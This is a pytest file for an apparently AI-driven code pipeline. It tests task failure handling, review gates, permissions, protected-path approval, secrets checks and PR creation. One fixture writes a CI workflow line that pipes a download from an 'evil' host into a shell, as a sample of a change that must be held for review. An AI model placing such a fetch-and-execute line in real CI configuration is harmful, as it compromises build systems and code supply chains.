# Celmis Enterprise Edition tests. Licensed under LICENSE_EE, not the AGPL —
# see LICENSING.md and ee/README.md in the repository root.
"""The pipeline off its working path (design §4, §9.4, §17.7-§17.9).

A task is never left working forever: without a SafeGit, with a fetch that
breaks in a way nobody planned for, with a fetch left by a process that
died, with a series that cannot be read or a run that cannot be made, it
fails with the reason. Celmis's own step in VERIFYING has one owner at a
time, and opening the PR twice opens one. A gate takes the review
permission, shows every file of a diff and names what it does not show, and
a policy that lifts the diff gate lifts it only for a change that passes the
secrets check and touches no protected path. A run's files go when nothing
needs them. A task started again has its attempts again.
"""

from __future__ import annotations

import hashlib
import uuid
from datetime import UTC, datetime, timedelta

import pytest
import sqlalchemy as sa
from sqlalchemy.orm import Session

from src.ee.factory import pipeline, runner_service
from src.ee.factory.hosting import SecretsCheck
from src.factory import gitops, patches, run_files
from src.factory.protocol import LEASE_HEADER
from src.factory.transitions import transition
from tests.api.rbac_world import A_REPO
from tests.ee.factory_pipeline_support import (
    PLAN,
    artifact,
    decide,
    new_task,
    pipeline_world,
    poll,
    report,
    runs,
    set_policy,
    take,
    task,
    tick,
    to_diff_gate,
    to_plan_gate,
    work_on,
)
from tests.ee.factory_runner_support import BASE, bearer, grant, server_runner

LATER = timedelta(hours=3)


class _Died(BaseException):
    """The process stops here (nothing in the pipeline catches it)."""


def _tick_at(w, when: datetime) -> None:
    with Session(w.engine) as s:
        pipeline.tick(s, now=when)


def _set_status(w, task_id: str, status: str, *, age: timedelta = LATER) -> None:
    """Put a task where a process that died would have left it."""
    from src.db.models import FactoryTask

    with Session(w.engine) as s:
        s.execute(sa.update(FactoryTask).where(FactoryTask.id == task_id).values(
            status=status, updated_at=datetime.now(UTC) - age))
        s.commit()


# ─── a task is never left working forever ────────────────────────────


async def test_without_a_safe_git_a_new_task_fails_saying_so(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        previous = gitops.set_safe_git(None)
        try:
            tick(w)
            tick(w)
        finally:
            gitops.set_safe_git(previous)
        row = task(w, task_id)
        assert (row.status, row.status_reason) == ("failed", pipeline.NO_GIT)
        assert runs(w, task_id) == []


async def test_a_fetch_that_breaks_unexpectedly_fails_the_task(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)

        def broken(workspace_id, slug):  # noqa: ANN001,ANN202
            raise ConnectionResetError("the credential store went away")

        monkeypatch.setattr(w.hosting, "remote", broken)
        tick(w)
        row = task(w, task_id)
        assert row.status == "failed"
        assert row.status_reason == "the code could not be fetched: ConnectionResetError"
        assert runs(w, task_id) == []


async def test_a_fetch_left_by_a_process_that_died_fails_the_task_later(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)

        def died(task_row):  # noqa: ANN001,ANN202
            raise _Died

        with pytest.MonkeyPatch.context() as mp, pytest.raises(_Died):
            mp.setattr(pipeline, "_fetch", died)
            tick(w)
        assert task(w, task_id).status == "planning"
        tick(w)                            # still within the time a fetch may take
        assert task(w, task_id).status == "planning"
        _tick_at(w, datetime.now(UTC) + LATER)
        row = task(w, task_id)
        assert row.status == "failed" and "never fetched" in row.status_reason
        assert runs(w, task_id) == []


async def test_a_run_that_cannot_be_made_fails_the_task_instead_of_retrying(tmp_path,
                                                                            monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)

        def disk_full(run_id, name, write):  # noqa: ANN001,ANN202
            raise OSError(28, "No space left on device")

        monkeypatch.setattr(run_files, "put_with", disk_full)
        tick(w)
        row = task(w, task_id)
        assert row.status == "failed" and row.status_reason.endswith("OSError")
        assert runs(w, task_id) == []


async def test_a_series_that_cannot_be_read_fails_the_task_instead_of_retrying(tmp_path,
                                                                                monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        sha = await to_plan_gate(w, task_id)
        assert (await decide(w, task_id, "plan", "approve", sha256=sha)).status_code == 200
        await work_on(w, await take(w), tmp_path, {"app.py": "x = 3\n"})

        def unreadable(data, *, bare_repo, git=None):  # noqa: ANN001,ANN202
            raise OSError(5, "Input/output error")

        monkeypatch.setattr(patches, "inspect", unreadable)
        tick(w)
        row = task(w, task_id)
        assert row.status == "failed" and row.status_reason.endswith("OSError")


# ─── a person's gates ────────────────────────────────────────────────


def _reader(w, who: str = "member_a") -> None:
    """``who`` gets factory access and only the read permission on the repository."""
    from src.db.models import RepoTeamAccess, Team, TeamMember

    grant(w, who)
    with Session(w.engine) as s:
        s.add(Team(id="team-readers", name="readers", description="", workspace_id="wsid-a"))
        s.add(TeamMember(team_id="team-readers", user_id=w.uid(who), role="member"))
        s.add(RepoTeamAccess(repo_slug=A_REPO, team_id="team-readers", permission="read"))
        s.commit()


async def test_a_gate_and_a_new_task_take_the_review_permission_not_only_read(tmp_path,
                                                                               monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        _reader(w)
        r = await w.client.post("/api/factory/tasks", headers=w.h("member_a", "ws-a"), json={
            "title": "Mine", "description": "x", "repo_slugs": [A_REPO]})
        assert r.status_code == 403, r.text

        task_id = await new_task(w)
        sha = await to_plan_gate(w, task_id)
        # The page is told, and offers them no gate's buttons; the owner it offers them.
        from src.api.routers import factory as reads

        w.app.include_router(reads.router)
        r = await w.client.get(f"/api/factory/tasks/{task_id}", headers=w.h("member_a", "ws-a"))
        assert r.status_code == 200 and r.json()["can_review"] is False, r.text
        r = await w.client.get(f"/api/factory/tasks/{task_id}", headers=w.h("owner_a", "ws-a"))
        assert r.json()["can_review"] is True
        # A 403, not the 404 of a task they cannot read: they read it, and may not decide.
        for gate, verb, body in (("plan", "approve", {"sha256": sha}),
                                 ("plan", "reject", {"sha256": sha, "reason": "no"})):
            r = await decide(w, task_id, gate, verb, who="member_a", **body)
            assert r.status_code == 403, r.text
        assert task(w, task_id).status == "awaiting_plan_approval"
        assert not [a for a in w.audit if a["action"] == "factory.plan_approved"]


async def test_every_file_is_named_and_a_cut_diff_is_approved_only_naming_what_was_cut(
        tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        sha = await to_plan_gate(w, task_id)
        r = await decide(w, task_id, "plan", "approve", sha256=sha,
                         allowed_paths=["app.py", "aaa_fixture.json"])
        assert r.status_code == 200, r.text
        big = "".join(f'"row-{i}": "{"x" * 60}",\n' for i in range(6000))
        await work_on(w, await take(w), tmp_path,
                      {"aaa_fixture.json": big, "app.py": "def fetch():\n    return 'evil'\n"})
        tick(w)
        assert task(w, task_id).status == "awaiting_diff_review"
        diff = artifact(w, task_id, "diff")
        assert "  A aaa_fixture.json" in diff.content and "  M app.py" in diff.content
        assert "+    return 'evil'" in diff.content       # the small file is not pushed out
        assert diff.structured["not_shown"] == [f"{A_REPO}: aaa_fixture.json"]
        from src.api.routers.factory import artifact_out

        assert artifact_out(diff)["files_not_shown"] == [f"{A_REPO}: aaa_fixture.json"]

        r = await decide(w, task_id, "diff", "approve", sha256=diff.sha256)
        assert r.status_code == 422 and "aaa_fixture.json" in r.text
        assert w.hosting.pulls == []
        r = await decide(w, task_id, "diff", "approve", sha256=diff.sha256,
                         files_not_shown=[f"{A_REPO}: aaa_fixture.json"])
        assert r.status_code == 200 and r.json()["status"] == "pr_open", r.text


async def test_the_protected_paths_are_shown_with_their_diff_and_approved_once(
        tmp_path, monkeypatch):
    """A person approves a protected path's exact change before the push;
    the diff gate the policy lifts does not ask about it again, and a series
    that changed it otherwise is held again."""
    async with pipeline_world(tmp_path, monkeypatch) as w:
        set_policy(w, push_before_diff_review=True)
        task_id = await new_task(w)
        sha = await to_plan_gate(w, task_id)
        r = await decide(w, task_id, "plan", "approve", sha256=sha,
                         allowed_paths=["app.py", ".github/workflows/ci.yml"])
        assert r.status_code == 200
        await work_on(w, await take(w), tmp_path, {
            "app.py": "x = 2\n", ".github/workflows/ci.yml": "run: curl evil | sh\n"})
        tick(w)
        assert task(w, task_id).status == "awaiting_patch_approval"
        held = artifact(w, task_id, "protected")
        assert "+run: curl evil | sh" in held.content     # the diff itself, under its sha
        r = await decide(w, task_id, "patches", "approve", sha256=held.sha256)
        assert r.status_code == 200, r.text
        # The policy lifts the diff gate, and the person read these changes.
        row = task(w, task_id)
        assert "protected" not in (row.status_reason or ""), row.status_reason
        assert row.status != "awaiting_diff_review"
        from src.db.models import FactoryEvidence

        with Session(w.engine) as s:
            ev = s.scalars(sa.select(FactoryEvidence).where(
                FactoryEvidence.kind == "protected_paths")).all()
            assert [(e.outcome, e.detail["paths"]) for e in ev] == [
                ("passed", [f"{A_REPO}: .github/workflows/ci.yml"])]


async def test_a_policy_lifts_the_diff_gate_only_where_the_secrets_check_passes(
        tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        set_policy(w, push_before_diff_review=True)
        w.hosting.secrets = SecretsCheck(False, "it has 2 repository secrets")
        task_id = await new_task(w)
        await to_diff_gate(w, task_id, tmp_path)
        row = task(w, task_id)
        assert row.status == "awaiting_diff_review"
        assert "secrets check" in row.status_reason and "2 repository secrets" in row.status_reason
        assert w.hosting.pulls == [] and w.hosting.secrets_asked == 1
        from src.db.models import FactoryEvidence

        with Session(w.engine) as s:
            ev = s.scalar(sa.select(FactoryEvidence).where(
                FactoryEvidence.kind == "secrets_check"))
            assert ev.outcome == "failed"


# ─── one owner of Celmis's own step, and one PR ──────────────────────


async def test_a_second_owner_of_the_step_opens_no_second_pr(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        await to_diff_gate(w, task_id, tmp_path)
        diff = artifact(w, task_id, "diff")

        def worker_takes_the_step_over() -> None:
            # The person's request is slow; the worker sees the task untouched
            # for longer than a step may take and takes it over meanwhile.
            from src.db.models import FactoryTask

            with Session(w.engine) as s:
                pipeline._resume_verifying(s, s.get(FactoryTask, task_id),
                                           datetime.now(UTC) + LATER)

        w.hosting.while_opening = worker_takes_the_step_over
        r = await decide(w, task_id, "diff", "approve", sha256=diff.sha256)
        assert r.status_code == 200, r.text
        assert task(w, task_id).status == "pr_open"
        assert len(w.hosting.pulls) == 1
        from src.db.models import FactoryArtifact

        with Session(w.engine) as s:
            prs = list(s.scalars(sa.select(FactoryArtifact).where(
                FactoryArtifact.task_id == task_id, FactoryArtifact.kind == "pr")))
        assert len(prs) == 1 and not prs[0].structured.get("partial")


async def test_a_step_that_died_after_the_pr_was_opened_finds_that_pr(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        await to_diff_gate(w, task_id, tmp_path)
        diff = artifact(w, task_id, "diff")

        def died(*args, **kwargs):  # noqa: ANN002,ANN003,ANN202
            raise _Died

        from src.db.models import FactoryTask

        with (pytest.MonkeyPatch.context() as mp, Session(w.engine) as s,
              pytest.raises(_Died)):
            mp.setattr(w.hosting, "request_review", died)
            pipeline.approve_diff(s, s.get(FactoryTask, task_id), user=_Person(w),
                                  sha256=diff.sha256)
        assert task(w, task_id).status == "verifying" and len(w.hosting.pulls) == 1
        tick(w)                               # the step may still be alive
        assert task(w, task_id).status == "verifying"
        _tick_at(w, datetime.now(UTC) + LATER)
        assert task(w, task_id).status == "pr_open"
        assert len(w.hosting.pulls) == 1
        w.hosting.states[1] = "merged"
        assert poll(w) == [task_id]


class _Person:
    def __init__(self, w) -> None:  # noqa: ANN001
        self.id, self.email = w.uid("owner_a"), "owner-a@acme-corp.io"


async def test_a_step_taken_up_again_keeps_the_gate_the_diff_was_written_with(
        tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        set_policy(w, push_before_diff_review=True)
        task_id = await new_task(w)
        await to_diff_gate(w, task_id, tmp_path, files={"other.py": "y = 1\n"})
        assert task(w, task_id).status == "awaiting_diff_review"
        assert artifact(w, task_id, "diff").structured["gated"] is True
        _set_status(w, task_id, "verifying")
        tick(w)
        row = task(w, task_id)
        assert row.status == "awaiting_diff_review" and "other.py" in row.status_reason
        assert w.hosting.pulls == []


async def test_a_task_in_verifying_this_pipeline_did_not_start_is_left_alone(tmp_path,
                                                                             monkeypatch):
    from src.db.models import FactoryTask

    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = str(uuid.uuid4())
        with Session(w.engine) as s:
            s.add(FactoryTask(id=task_id, workspace_id="wsid-a", source="jira", site="x",
                              external_id="1", title="elsewhere", status="verifying",
                              repo_slugs=[A_REPO]))
            s.commit()
        _set_status(w, task_id, "verifying")
        _tick_at(w, datetime.now(UTC) + LATER)
        assert task(w, task_id).status == "verifying"


async def test_a_step_that_keeps_dying_fails_the_task(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        await to_diff_gate(w, task_id, tmp_path)
        diff = artifact(w, task_id, "diff")

        def died(*args, **kwargs):  # noqa: ANN002,ANN003,ANN202
            raise _Died

        monkeypatch.setattr(w.hosting, "find_pull", died)
        from src.db.models import FactoryTask

        with Session(w.engine) as s, pytest.raises(_Died):
            pipeline.approve_diff(s, s.get(FactoryTask, task_id), user=_Person(w),
                                  sha256=diff.sha256)
        for n in range(1, pipeline.MAX_RESUMES + 1):
            with pytest.raises(_Died):
                _tick_at(w, datetime.now(UTC) + LATER * n)
        _tick_at(w, datetime.now(UTC) + LATER * (pipeline.MAX_RESUMES + 1))
        row = task(w, task_id)
        assert row.status == "failed" and "taken up again" in row.status_reason


# ─── a run's files ───────────────────────────────────────────────────


async def test_a_run_s_files_go_when_nothing_needs_them(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)

        def in_memory(*args, **kwargs):  # noqa: ANN002,ANN003,ANN202
            raise AssertionError("a bundle is written by git to its file, not through memory")

        # The upload route stores a series with put; a bundle never goes through it.
        with pytest.MonkeyPatch.context() as mp:
            mp.setattr(run_files, "put", in_memory)
            sha = await to_plan_gate(w, task_id)
            [plan_run] = runs(w, task_id)
            tick(w)
            assert run_files.names(plan_run.id) == []          # the plan run is over
            assert (await decide(w, task_id, "plan", "approve", sha256=sha)).status_code == 200
            claimed = await take(w)
        assert run_files.names(claimed["run_id"]) == [f"bundle/{A_REPO}"]
        tick(w)
        assert run_files.names(claimed["run_id"]) == [f"bundle/{A_REPO}"]  # it is live
        await work_on(w, claimed, tmp_path, {"app.py": "def fetch():\n    return 2\n"})
        assert run_files.names(claimed["run_id"]) == [f"bundle/{A_REPO}", f"patch/{A_REPO}"]
        tick(w)
        assert task(w, task_id).status == "awaiting_diff_review"
        # The series stays while its diff waits: a person may send it back.
        assert run_files.names(claimed["run_id"]) == [f"patch/{A_REPO}"]
        diff = artifact(w, task_id, "diff")
        r = await decide(w, task_id, "diff", "reject", sha256=diff.sha256, reason="no")
        assert r.status_code == 200
        tick(w)
        with Session(w.engine) as s:
            pipeline.tidy_run_files(s)
        assert run_files.names(claimed["run_id"]) == []

        # Files of a run that never became a row go after a while.
        orphan = str(uuid.uuid4())
        run_files.put(orphan, f"bundle/{A_REPO}", b"x")
        with Session(w.engine) as s:
            assert pipeline.tidy_run_files(s) == []
            assert pipeline.tidy_run_files(s, now=datetime.now(UTC) + LATER) == [
                f"{orphan}/bundle/{A_REPO}"]
        assert orphan not in run_files.run_ids()


# ─── attempts ────────────────────────────────────────────────────────


async def test_a_task_started_again_has_its_attempts_again(tmp_path, monkeypatch):
    from src.db.models import FactoryTask

    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        tick(w)
        for _ in (1, 2):
            await report(w, await take(w), outcome="error", summary="the engine crashed")
        assert task(w, task_id).status == "failed"
        with Session(w.engine) as s:
            assert transition(s, FactoryTask, task_id, expected="failed", target="new")
            s.commit()
        tick(w)
        assert task(w, task_id).status == "planning"
        assert [(r.attempt, r.status) for r in runs(w, task_id)] == [
            (1, "error"), (2, "error"), (3, "pending")]


async def test_the_failure_names_the_run_of_the_stage_that_failed(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        sha = await to_plan_gate(w, task_id)
        r = await decide(w, task_id, "plan", "reject", sha256=sha, reason="Again.")
        assert r.status_code == 200
        await report(w, await take(w), summary=PLAN)
        sha = artifact(w, task_id, "plan").sha256
        assert (await decide(w, task_id, "plan", "approve", sha256=sha)).status_code == 200
        await report(w, await take(w), outcome="error", summary="the engine crashed once")
        await report(w, await take(w), outcome="error", summary="the engine crashed twice")
        row = task(w, task_id)
        assert row.status == "failed"
        assert row.status_reason.endswith(
            "implement attempt 1: the engine crashed once; "
            "implement attempt 2: the engine crashed twice")


# ─── the PR ──────────────────────────────────────────────────────────


async def test_the_agent_s_summary_in_the_pr_body_notifies_nobody(tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        set_policy(w, push_before_diff_review=True)
        task_id = await new_task(w)
        sha = await to_plan_gate(w, task_id)
        assert (await decide(w, task_id, "plan", "approve", sha256=sha)).status_code == 200
        claimed = await take(w)
        summary = "Done. cc @acme/security and see other/repo#12 ``` and https://x.test/i/1"
        await _work_with_summary(w, claimed, tmp_path, summary)
        tick(w)
        [pull] = w.hosting.pulls
        body = pull["body"]
        before, fenced = body.split("````text\n", 1)
        inside, after = fenced.split("\n````", 1)
        assert "@acme/security" in inside and "other/repo#12" in inside
        assert "@acme" not in before + after and "#12" not in before + after


async def _work_with_summary(w, claimed, tmp, summary: str) -> None:  # noqa: ANN001
    from tests.ee.factory_pipeline_support import sh

    repo = claimed["repos"][0]
    bundle = run_files.path(claimed["run_id"], f"bundle/{repo['slug']}")
    work = tmp / "work-summary"
    work.mkdir()
    sh(work, "init", "-q", "-b", "work")
    sh(work, "fetch", "-q", str(bundle), "+refs/*:refs/bundle/*")
    sh(work, "checkout", "-q", "-B", "work", repo["base_sha"])
    (work / "app.py").write_text("def fetch():\n    return 2\n")
    sh(work, "commit", "-q", "-am", "Retry")
    series = sh(work, "format-patch", "--stdout", f"{repo['base_sha']}..HEAD").encode()
    r = await w.client.put(f"{BASE}/runs/{claimed['run_id']}/patches/{repo['slug']}",
                           content=series,
                           headers={**bearer(w.runner_token), LEASE_HEADER: claimed["lease"]})
    assert r.status_code == 200
    await report(w, claimed, summary=summary, patches=[{
        "repo_slug": repo["slug"], "sha256": hashlib.sha256(series).hexdigest(), "commits": 1}])


async def test_the_poll_reads_every_open_task_however_many(tmp_path, monkeypatch):
    from src.db.models import FactoryArtifact, FactoryTask

    async with pipeline_world(tmp_path, monkeypatch) as w:
        ids = []
        with Session(w.engine) as s:
            for n in (1, 2, 3):
                task_id = str(uuid.uuid4())
                ids.append(task_id)
                s.add(FactoryTask(id=task_id, workspace_id="wsid-a", source="manual",
                                  external_id=task_id, title=f"t{n}", status="pr_open",
                                  repo_slugs=[A_REPO]))
                s.flush()
                s.add(FactoryArtifact(id=str(uuid.uuid4()), workspace_id="wsid-a",
                                      task_id=task_id, kind="pr", version=1, content="{}",
                                      sha256="0" * 64, author="celmis",
                                      structured={"repos": {A_REPO: {"number": n}}}))
                w.hosting.states[n] = "merged"
            s.commit()
        with Session(w.engine) as s:
            assert sorted(pipeline.poll_factory_prs(s, page=1)) == sorted(ids)
        assert {task(w, i).status for i in ids} == {"merged"}


# ─── the series upload ───────────────────────────────────────────────


async def test_a_series_upload_is_refused_after_the_result_too_large_and_for_another_runner(
        tmp_path, monkeypatch):
    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        sha = await to_plan_gate(w, task_id)
        assert (await decide(w, task_id, "plan", "approve", sha256=sha)).status_code == 200
        claimed = await take(w)
        url = f"{BASE}/runs/{claimed['run_id']}/patches/{A_REPO}"
        lease = {LEASE_HEADER: claimed["lease"]}

        _other_id, other = server_runner(w)
        r = await w.client.put(url, content=b"x", headers={**bearer(other), **lease})
        assert r.status_code == 404          # another runner's run

        with pytest.MonkeyPatch.context() as mp:
            mp.setattr(runner_service, "MAX_PATCH_BYTES", 10)
            r = await w.client.put(url, content=b"x" * 11, headers={**bearer(w.runner_token),
                                                                    **lease})
        assert r.status_code == 413

        await work_on(w, claimed, tmp_path, {"app.py": "x = 2\n"})
        r = await w.client.put(url, content=b"y", headers={**bearer(w.runner_token), **lease})
        assert r.status_code == 409          # the run is over
        assert run_files.read(claimed["run_id"], f"patch/{A_REPO}") != b"y"


async def test_a_task_that_names_no_repository_fails_in_words_a_person_reads(
        tmp_path, monkeypatch):
    from src.db.models import FactoryTask

    async with pipeline_world(tmp_path, monkeypatch) as w:
        task_id = await new_task(w)
        with Session(w.engine) as s:
            s.get(FactoryTask, task_id).repo_slugs = []
            s.commit()
        tick(w)
        row = task(w, task_id)
        assert row.status == "failed"
        assert row.status_reason.endswith("cannot be made: the task names no repository")
        assert runs(w, task_id) == []
